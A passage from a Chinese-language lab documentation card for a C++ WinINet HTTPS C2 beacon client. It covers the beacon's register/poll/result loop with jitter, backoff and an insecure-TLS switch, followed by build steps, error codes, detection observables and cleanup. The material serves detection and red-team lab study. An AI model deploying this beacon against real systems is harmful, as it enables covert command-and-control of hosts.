                      static_cast<unsigned>(GetTickCount64() >> 32)};
    std::mt19937_64 rng(seq);
    bool registered = false;
    unsigned long long backoff_ms = 1000;

    while (!stop_requested()) {
        try {
            if (!registered) {
                do_register(session, cfg, state);
                registered = true;
                backoff_ms = 1000;
            }
            TaskInfo task;
            const bool has_task = do_poll(session, cfg, state, task);
            if (has_task) do_result(session, cfg, state, task);
            backoff_ms = 1000;
            if (cfg.once) return 0; // --once：完成一次 register→poll（→result）后退出 0
            if (stop_requested()) break;

            const unsigned long long sleep_ms = compute_sleep_ms(cfg, rng);
            LogFields sl = make_log("DEBUG", "sleep.start", state.sid, "", 0, "sleeping before next poll");
            sl.has_duration = true;
            sl.duration_ms = static_cast<long long>(sleep_ms);
            log_json(sl);
            interruptible_sleep_ms(sleep_ms);
        } catch (const AppError& e) {
            LogFields lf = make_log("ERROR", e.event.empty() ? "run.fail" : e.event.c_str(), state.sid,
                                    e.tid, e.rc, e.msg);
            lf.err = e.err + (e.detail.empty() ? std::string() : ": " + e.detail);
            lf.remote_addr = cfg.host + ":" + std::to_string(cfg.port);
            if (e.rc == 2 && !cfg.once && !stop_requested()) {
                // 网络类/远端不可用：重置 WinINet 句柄并按 1s→2s→…→30s 退避重试，不返回 0。
                log_json(lf);
                LogFields retry = make_log("WARN", "retry.backoff", state.sid, e.tid, e.rc,
                                           "transient failure; resetting session and retrying");
                retry.has_duration = true;
                retry.duration_ms = static_cast<long long>(backoff_ms);
                log_json(retry);
                session.reset();
                interruptible_sleep_ms(backoff_ms);
                backoff_ms = std::min<unsigned long long>(backoff_ms * 2, 30000);
                continue;
            }
            log_json(lf);
            return e.rc;
        }
    }

    LogFields lf = make_log("INFO", "shutdown", state.sid, "", 0, "stop requested; exiting");
    log_json(lf);
    return 0;
}

int main(int argc, char** argv) {
    CliOptions cli;
    try {
        parse_cli(argc, argv, cli);
    } catch (const AppError& e) {
        LogFields lf = make_log("ERROR", "config.fail", "", "", e.rc, e.msg);
        lf.err = e.err + (e.detail.empty() ? std::string() : ": " + e.detail);
        log_json(lf);
        return e.rc;
    }
    if (cli.help) {
        print_usage(stdout);
        return 0;
    }

    Config cfg;
    try {
        load_config(cli, cfg);
    } catch (const AppError& e) {
        LogFields lf = make_log("ERROR", e.event.empty() ? "config.fail" : e.event.c_str(), "", "", e.rc,
                                e.msg);
        lf.err = e.err + (e.detail.empty() ? std::string() : ": " + e.detail);
        log_json(lf);
        return e.rc;
    }

    if (!SetConsoleCtrlHandler(console_ctrl_handler, TRUE)) {
        // 无法注册控制台处理器时仍可运行；--once 或错误分支可正常退出。
    }
    if (cfg.insecure) {
        LogFields w = make_log("WARN", "tls.insecure", "", "", 0,
                               "insecure=true: server certificate validation disabled (isolated lab only)");
        log_json(w);
    }
    {
        LogFields info = make_log("INFO", "config.loaded", "", "", 0,
                                  "target https://" + cfg.host + ":" + std::to_string(cfg.port) + cfg.uri);
        log_json(info);
    }

    try {
        WinInetSession session(cfg);
        return run_beacon(cfg, session);
    } catch (const AppError& e) {
        LogFields lf = make_log("ERROR", e.event.empty() ? "run.fail" : e.event.c_str(), "", e.tid, e.rc,
                                e.msg);
        lf.err = e.err + (e.detail.empty() ? std::string() : ": " + e.detail);
        lf.remote_addr = cfg.host + ":" + std::to_string(cfg.port);
        log_json(lf);
        return e.rc;
    }
}
```
条件：`--once` 完成一次注册→轮询（→必要时回传结果）即退出 0，适合单次验收；不带 `--once` 时持续循环，Ctrl+C 后最多 100 ms 内关闭句柄并记 `shutdown` 退出 0；`rc=1/3/4` 的失败不重试。
检测/噪声：循环模式产生周期连接（默认 60 秒 ±20%，即约 48–72 秒）与重复 POST；瞬时失败重试产生 1、2、4、…、30 秒的短间隔重连直到恢复；`--once` 仅产生一次注册与一次轮询（有任务时一次结果回传）；休眠按 100 ms 分片检查停止标志。

构建：在 `x64 Native Tools Command Prompt for VS 2022`（MSVC 19.3x，Windows SDK 10.0.22621）执行 `cl /nologo /std:c++17 /EHsc /W4 /utf-8 beacon_wininet.cpp /link wininet.lib crypt32.lib`，生成 `beacon_wininet.exe`；不提交可执行文件、PDB 或中间文件。运行示例（回环靶场）：先设 `set CSKF_AUTH_TOKEN=<AUTH_TOKEN>`，再执行 `beacon_wininet.exe --once --config .\cskf.json`；`--help` 输出用法。`<AUTH_TOKEN>` 也可放在未入库的本地 JSON，但不要写入示例模板或版本库。
静态检查：本机未安装 MSVC 19.3x（只有 VS2015 14.0 的 `cl`，不支持 C++17），因此未执行上述 `cl` 构建，也未在 Windows SDK 10.0.22621 下验证编译；已用 MinGW-w64 g++ 16.1.0（UCRT64）对同一源码以 `-std=c++17 -Wall -Wextra -Wpedantic -D_WIN32_WINNT=0x0A00` 编译、链接 `-lwininet -lcrypt32` 通过，并在临时目录用本地回环自签 HTTPS 测试服务核对过严格模式失败（12045→退出 3）、`--insecure` 下注册/轮询/结果回传（退出 0）、错误令牌 401（退出 4）、204/配置错误与 JSONL 日志格式；临时证书、脚本、二进制与输出已删除。这些自检不等同 MSVC 构建或正式靶场实测，证据状态保持 `文档核对`。

## 预期行为与失败分支

成功路径（`--once`）：`config.loaded` → `register.ok`（采用服务端 `interval`/`jitter`/`max_frame` 与 `sid`）→ `beacon.sent` → 服务端 `204` 记 `poll.empty` 或 `200` 记 `task.recv`（有任务时继续 `result.sent` 与 `result.ack`）→ 退出 0。循环模式在每轮成功后按 `interval × (1 ± jitter/100)` 休眠（抖动为区间内均匀分布，下限不低于 10%；`jitter=0` 为固定周期），直到 Ctrl+C 退出 0。服务端返回 `task` 时，本卡只提交传输桩结果（`transport=wininet-stub`、`executed=false`、`rc=0`、`err=E_OK`），不执行 `command`；服务端会将该任务记为 `completed`，这是传输验证的预期行为，接入真实执行器时需改 `data` 与 `rc`/`err`。

| 失败场景 | 退出码 | 短码与日志事件 |
| --- | --- | --- |
| 未知命令行参数、缺值、`--auth-token` 被拒 | 1 | `E_ARG`，`config.fail` |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 1 | `E_ARG`，`config.fail` |
| 缺少 `auth_token`、令牌长度/字符非法 | 1 | `E_ARG`，`config.fail`（不打印令牌） |
| `c2_host`/`uri`/`user_agent` 格式非法，`c2_port`（1–65535）、`beacon_interval`（1–86400）、`jitter`（0–90）、`max_frame`（1024–4194304）、`log_level` 越界/非法 | 1 | `E_ARG`，`config.fail` |
| 配置文件 JSON 语法错误、BOM、重复键、非 UTF-8、顶层非对象 | 3 | `E_JSON`，`config.fail` |
| 配置文件字段类型不符、环境变量数值或布尔解析失败 | 3 | `E_VERIFY`，`config.fail` |
| 连接被拒、DNS 解析失败、连接重置、不可达、3xx/未列状态、407 | 2 | `E_NET`，`<阶段>.send`/`<阶段>.resp`（如 `register.send`） |
| 请求或等待超时 | 2 | `E_TIMEOUT`，`<阶段>.send`（WinINet 12002） |
| 默认证书校验失败（未知 CA、主机名不符、过期、吊销失败等） | 3 | `E_VERIFY`，`register.send`（如 12045/12038/12037/12057/12170） |
| 响应非 JSON、带 BOM、重复键、顶层非对象 | 3 | `E_JSON`，`<阶段>.resp` |
| 响应信封 `v` 非 1、未知 `type`、`seq`/`total` 非法或 `total>1`、`enc` 非 `json`、`sid`/`tid` 不匹配或格式错误 | 3 或 1 | 按 D03：`E_VERSION`/`E_TYPE`/`E_FRAG`/`E_VERIFY`（3），字段格式/缺失按 `E_ARG`（1） |
| 请求体或响应体超过 `<MAX_FRAME>` | 3 | `E_FRAME` |
| 服务端 `error` 信封 `err` 与 `rc` 不一致或信封畸形 | 按 HTTP 兜底（200 为 3） | 200 为 `E_VERIFY`；其他状态按状态兜底 |
| `401`（合法信封 `E_AUTH`/`E_PERM` 或兜底） | 4 | `E_AUTH`/`E_PERM`，`register.resp`/`poll.resp`/`result.resp` |
| `404`；`409` 合法信封 `E_FRAG`；`413` | 1 / 3 / 3 | `E_NOT_FOUND` / `E_FRAG` / `E_FRAME` |
| `409` 合法信封 `E_TIMEOUT`、`429 E_RATE_LIMIT`、`503 E_INTERNAL` | 2 | 瞬时错误：`--once` 直接退出 2；循环模式 `retry.backoff` 后继续 |
| `result` 单分片请求收到 `202` 或 ack 字段不符（`received` 非 true、`task_state` 非枚举、`sid`/`tid` 不匹配） | 3 | `E_VERIFY`，`result.resp` |
| 多分片 `task`（`total>1`） | 3 | `E_FRAG`，`poll.resp` |

循环模式只对退出码 2 的瞬时错误重试：重置 WinINet 根/连接句柄但不丢弃已注册的 `sid`，退避 1、2、4、…、上限 30 秒；若注册阶段失败则重试注册。退出码 1、3、4 与 Ctrl+C 不重试。`--once` 下任何失败立即按对应退出码结束；`--poll` 的 `204` 是正常结果，不记错误也不返回非 0。分片重组（D03 第 5 节）、多片 `result` 上传（`202` 部分确认循环）和命令执行不在本卡范围。

## 对应检测观测

以下为按本卡实现与库内资料可对应的观测点，均未在正式环境中实测；规则命中与误报需按所在环境的日志前提验证。

- 主机侧 WinINet ETW：提供程序 `Microsoft-Windows-WinINet`，Analytic 通道（事件查看器 `Applications and Services Logs/Microsoft/Windows/WinINet/Analytic`）可记录 WinINet 视角的 HTTP 请求/响应头与代理、DNS、TCP、Cookie 活动；管理员可用 `logman start "wininettrace" -p "microsoft-windows-wininet" -o wininettrace.etl -ets` 采集，`logman stop "wininettrace" -ets` 停止并用 `tracerpt` 解码。该跟踪可能包含 `Authorization: Bearer` 请求头，ETL 须限权保存、分析后删除。程序自身的 `tls.cert` DEBUG 日志给出 `secure=`、证书主题与 SHA-256 前缀，可用于与会话 ID 对齐。
- 主机侧 Sysmon：Event ID 3 `NetworkConnect`（默认未启用；记录发起连接的进程 `ProcessId`/`ProcessGuid`、目的 IP 与端口）对应每轮 `<C2_HOST>:<C2_PORT>` 的 HTTPS 连接；Event ID 22 `DnsQuery`（Windows 8.1+；解析 `<C2_HOST>` 域名时产生，使用回环 IP 默认值时无 DNS 查询）。参见 [Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)。
- 网络与代理：固定 `POST <URI>/register`（启动一次）、周期 `POST <URI>/poll`（默认 60 秒 ±20%）、有任务时 `POST <URI>/result`；UA 为 `<USER_AGENT>`，请求头 `Content-Type: application/json;charset=utf-8`、`Accept: application/json`、`Authorization: Bearer`；响应形态为 `204`（无体）、`200` 单分片 JSON 信封、失败时 `4xx/5xx` + `error` 信封。代理/Zeek HTTP 日志可按 `method`、`uri`、`user_agent`、`request_body_len` 与固定周期聚合；本卡不保证覆盖 `POST` 体内容（取决于是否解密）。
- TLS 与证书：`<C2_HOST>` 为域名时 ClientHello 带 SNI，为 IP 字面量时不带 SNI；握手由 Windows Schannel 完成，TLS 版本/密码套件受系统策略影响，JA3/JA4 随 Windows 版本与补丁变化，不能单独归因于本程序。证书异常（自签/未知 CA、主体或 SAN 与 `<C2_HOST>` 不符、过期、吊销失败）在证书消息与 `tls.cert` 日志中可见；严格模式握手直接失败（12037/12038/12045/12057/12170 等），`--insecure` 模式仍发送相同握手与证书。参见 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 的 TLS 指纹与 HTTP 特征条目。
- ATT&CK 映射：`T1071.001`（Application Layer Protocol: Web Protocols，HTTP/S 承载命令与结果）与 `T1573.002`（Encrypted Channel: Asymmetric Cryptography，TLS 握手建立加密信道）；二者均属 Command and Control。库内跨卡统一检测映射（R-C2X-D15 的 `检测映射-C2网络.md`、R-C2X-D16 的 `检测映射-主机与内存.md`）尚未入库，写卡时回填；现有可衔接资料为 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sigma 规则](../../../../检测响应/Sigma规则/README.md)（含 Sysmon 网络连接与 DNS 规则方向）。
- 检测盲区：只在回环 `<C2_HOST>=127.0.0.1` 运行时没有物理网络与 DNS 流量，Sysmon 3 可能记录回环连接但代理/NDR 不可见；未启用 WinINet Analytic 通道或无 Sysmon 时，主机侧只能靠进程/文件与后续模块行为；加密后内容不可见，周期、目的、证书与进程关联是主要判据；`--insecure` 不改变网络侧的 SNI/证书/指纹，只让原本应失败的自签握手完成。

## 清理与回滚

- 运行结束：`--once` 自动退出；循环模式按 Ctrl+C，程序在最多约 100 ms 内关闭 WinINet 句柄并记 `shutdown`，退出码 0。用 `tasklist | findstr beacon_wininet` 确认进程已退出，`netstat -ano | findstr :<C2_PORT>` 确认本机无残留监听或连接（客户端不应监听端口）。
- 程序本身不写注册表、服务、计划任务、启动项或本地日志文件，也不修改系统信任存储。若实验者用 `CSKF_AUTH_TOKEN` 在命令行会话中设置，关闭该终端窗口或 `set CSKF_AUTH_TOKEN=` 清除；若创建过含 `auth_token` 的本地 `cskf.json`，实验后删除该文件（不入库），并在服务端轮换或吊销 `<AUTH_TOKEN>`。
- 证书与测试服务：`--insecure` 不安装任何证书；若按 R-C2X-57 导入了自签测试根 CA，在 `certmgr.msc` 的“当前用户→受信任的根证书颁发机构→证书”中删除该测试 CA 并复核。停止自建测试服务端后，删除临时目录中的测试证书、私钥、服务端脚本、抓包与输出文件；不要删除唯一原件以外的文件。
- 可执行文件与中间文件：`beacon_wininet.exe`、`.obj`、`.pdb`、测试 `cskf.json`、ETL/日志与分析输出都按临时产物处理，清理命令示例（在项目临时目录执行）：`del beacon_wininet.exe beacon_wininet.obj beacon_wininet.pdb`、`del wininettrace.etl wininetracelog.xml`、`Remove-Item .\out\* -Recurse -Force`（确认目录均为实验自建临时目录后再执行）。若使用 `logman` 采集，先 `logman stop "wininettrace" -ets` 再删除 ETL。
- 快照回滚：涉及导入测试根 CA、安装测试服务或修改主机网络设置时，实验前保存隔离虚拟机快照，清理后核对根证书列表、进程、端口与配置文件状态；有残留时回滚快照。测试服务端若在受控主机运行，停止进程并删除其监听端口与测试数据目录。

## 来源与许可

### 库内文件

- [公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符映射、配置优先级、日志字段、退出码与错误短码。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：信封字段、`rc`/`err`、`error` 信封与校验顺序。
- [server/API契约.md](../server/API契约.md)（R-C2X-D04）：`/register`、`/poll`、`/result`、`/operator/*`、状态码、任务租约与示例。
- [代码卡 README](../README.md)、[控制通道与远程任务 README](../../README.md)：目录说明与相邻卡导航。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[Sigma 规则](../../../../检测响应/Sigma规则/README.md)：检测观测与衔接资料（均为库内静态/文档核对材料，未在本卡实测）。

### 官方文档与标准（取得日期 2026-12-22，本卡联网核对）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft Learn：InternetOpenA | <https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-internetopena> | 初始化 WinINet、访问类型 `INTERNET_OPEN_TYPE_PRECONFIG`/`DIRECT`/`PROXY`、默认回环绕过代理、失败返回 NULL 与 `GetLastError`、非服务/非 DllMain 限制 |
| Microsoft Learn：InternetConnectA | <https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-internetconnecta> | `INTERNET_SERVICE_HTTP`、主机名或点分十进制 IPv4、端口参数、HTTP 会话在事务时才建连、失败返回 NULL |
| Microsoft Learn：HttpOpenRequestA | <https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-httpopenrequesta> | `INTERNET_FLAG_SECURE`、`RELOAD`、`NO_CACHE_WRITE`、`NO_UI`、`NO_COOKIES`、`NO_AUTO_REDIRECT`、`PRAGMA_NOCACHE`、`IGNORE_CERT_CN_INVALID`/`IGNORE_CERT_DATE_INVALID` 的含义与返回 NULL |
| Microsoft Learn：HttpSendRequestA | <https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-httpsendrequesta> | POST 可选数据 `lpOptional`/`dwOptionalLength`、发送后读取状态码与响应头、`GetLastError` |
| Microsoft Learn：HttpQueryInfoA | <https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-httpqueryinfoa> | `HTTP_QUERY_STATUS_CODE` 与 `HTTP_QUERY_FLAG_NUMBER` 以 DWORD 取状态码 |
| Microsoft Learn：InternetQueryDataAvailable | <https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-internetquerydataavailable> | 返回可立即读取字节数；无数据且未到末尾时等待；读完声明数量前不重算 |
| Microsoft Learn：InternetReadFile | <https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-internetreadfile> | 顺序流读取；必须循环到返回 TRUE 且读取 0 字节；`NO_CACHE_WRITE` 与缓存说明 |
| Microsoft Learn：InternetCloseHandle | <https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-internetclosehandle> | 关闭单个句柄、终止挂起操作、异步关闭行为、失败返回 FALSE |
| Microsoft Learn：InternetSetOptionA / InternetQueryOptionA | <https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-internetsetoptiona>；<https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-internetqueryoptiona> | 设置/查询 Internet 选项的缓冲与长度语义、`ERROR_INVALID_PARAMETER` 条件 |
| Microsoft Learn：Option Flags（WinINet） | <https://learn.microsoft.com/en-us/windows/win32/wininet/option-flags> | `INTERNET_OPTION_SECURITY_FLAGS=31`、`SECURITY_FLAG_IGNORE_CERT_CN_INVALID`/`IGNORE_CERT_DATE_INVALID`/`IGNORE_UNKNOWN_CA`/`IGNORE_REVOCATION`/`IGNORE_WRONG_USAGE`、`INTERNET_OPTION_CONNECT_TIMEOUT`/`SEND_TIMEOUT`/`RECEIVE_TIMEOUT`/`CONNECT_RETRIES`、接收超时可延后至多 6 秒、事务完成后安全级别不可改 |
| Microsoft Learn：API Flags（WinINet） | <https://learn.microsoft.com/en-us/windows/win32/wininet/api-flags> | `INTERNET_FLAG_SECURE` 在 `InternetConnect`/`HttpOpenRequest` 的语义、`INTERNET_FLAG_IGNORE_CERT_CN_INVALID`/`IGNORE_CERT_DATE_INVALID` 的数值与作用范围 |
| Microsoft Learn：Error Messages（WinINet） | <https://learn.microsoft.com/en-us/windows/win32/wininet/wininet-errors> | 12037/12038/12039/12040/12045/12055/12056/12057/12169/12170/12002/12029/12031 等错误码名称与含义 |
| Microsoft Learn：WinINet ETW Tracing Support in Windows Vista（Microsoft 归档博客） | <https://learn.microsoft.com/zh-cn/archive/blogs/wndp/wininet-etw-tracing-support-in-windows-vista> | `logman start "wininettrace" -p "microsoft-windows-wininet" -o wininettrace.etl -ets`、`tracerpt` 解码 |
| Microsoft Learn：Part 2 – Exploring and Decoding ETW Providers using Event Log Channels（Microsoft 归档博客） | <https://learn.microsoft.com/en-us/archive/blogs/ntdebugging/part-2-exploring-and-decoding-etw-providers-using-event-log-channels> | `Microsoft-Windows-WinINet` Analytic 通道、`EventLog-Microsoft-Windows-WinINet-Analytic` 会话、HTTP 头/代理/DNS/Cookie/TCP 可见性 |
| Microsoft Learn：Sysmon v15.31（Sysinternals） | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | Event ID 3 `NetworkConnect` 默认未启用及进程/目的地址/端口字段；Event ID 22 `DnsQuery` 自 Windows 8.1 起、按进程记录查询（含缓存/失败） |
| MITRE ATT&CK：T1071.001 Web Protocols | <https://attack.mitre.org/techniques/T1071/001/> | 技术名称、编号与 HTTP/S 承载 C2 描述；T1071 子技术 |
| MITRE ATT&CK：T1573.002 Asymmetric Cryptography | <https://attack.mitre.org/techniques/T1573/002/> | 加密信道非对称密码子技术；原文把 SSL/TLS 握手归类为非对称密码 |
| RFC Editor：RFC 9110 / RFC 9112 / RFC 8259 / RFC 6585 / RFC 6750 | <https://www.rfc-editor.org/rfc/rfc9110>；<https://www.rfc-editor.org/rfc/rfc9112>；<https://www.rfc-editor.org/rfc/rfc8259>；<https://www.rfc-editor.org/rfc/rfc6585>；<https://www.rfc-editor.org/rfc/rfc6750> | 状态码语义（200/204/400/401/404/409/413/429/503）、HTTP/1.1 成帧与 `Content-Length`/`chunked`、JSON 语法与 UTF-8 无 BOM、429 与 `Retry-After`、Bearer 与 `WWW-Authenticate`；本卡沿用 D02/D03 已核对条目 |

### 许可与边界

- 本卡正文、C++17 源码与示例为项目原创内容，采用 MIT 许可；参考的库内文档与第三方规范名称、字段、URL 归各自发布方所有，仅作出处标注。
- Microsoft Learn 文档事实仅作技术引用，不复制其大段原文；Microsoft、WinINet、Windows 等名称为 Microsoft Corporation 的商标。MITRE ATT&CK 技术编号与名称来自 attack.mitre.org，归 The MITRE Corporation，具体使用条款以官网为准。
- 示例仅使用虚构或回环值：`127.0.0.1`、`8443`、`/api/v1`、`a1b2c3d4e5f60718`、`0f1e2d3c4b5a6978`、`lab-win01`、`labuser` 均来自 D02–D04 的隔离靶场示例，不代表真实资产；源码不含真实 C2 地址、令牌、凭据与密钥。仅用于已授权隔离靶场，`--insecure` 不得用于生产。
- 编写日期与取得日期：2026-12-22。
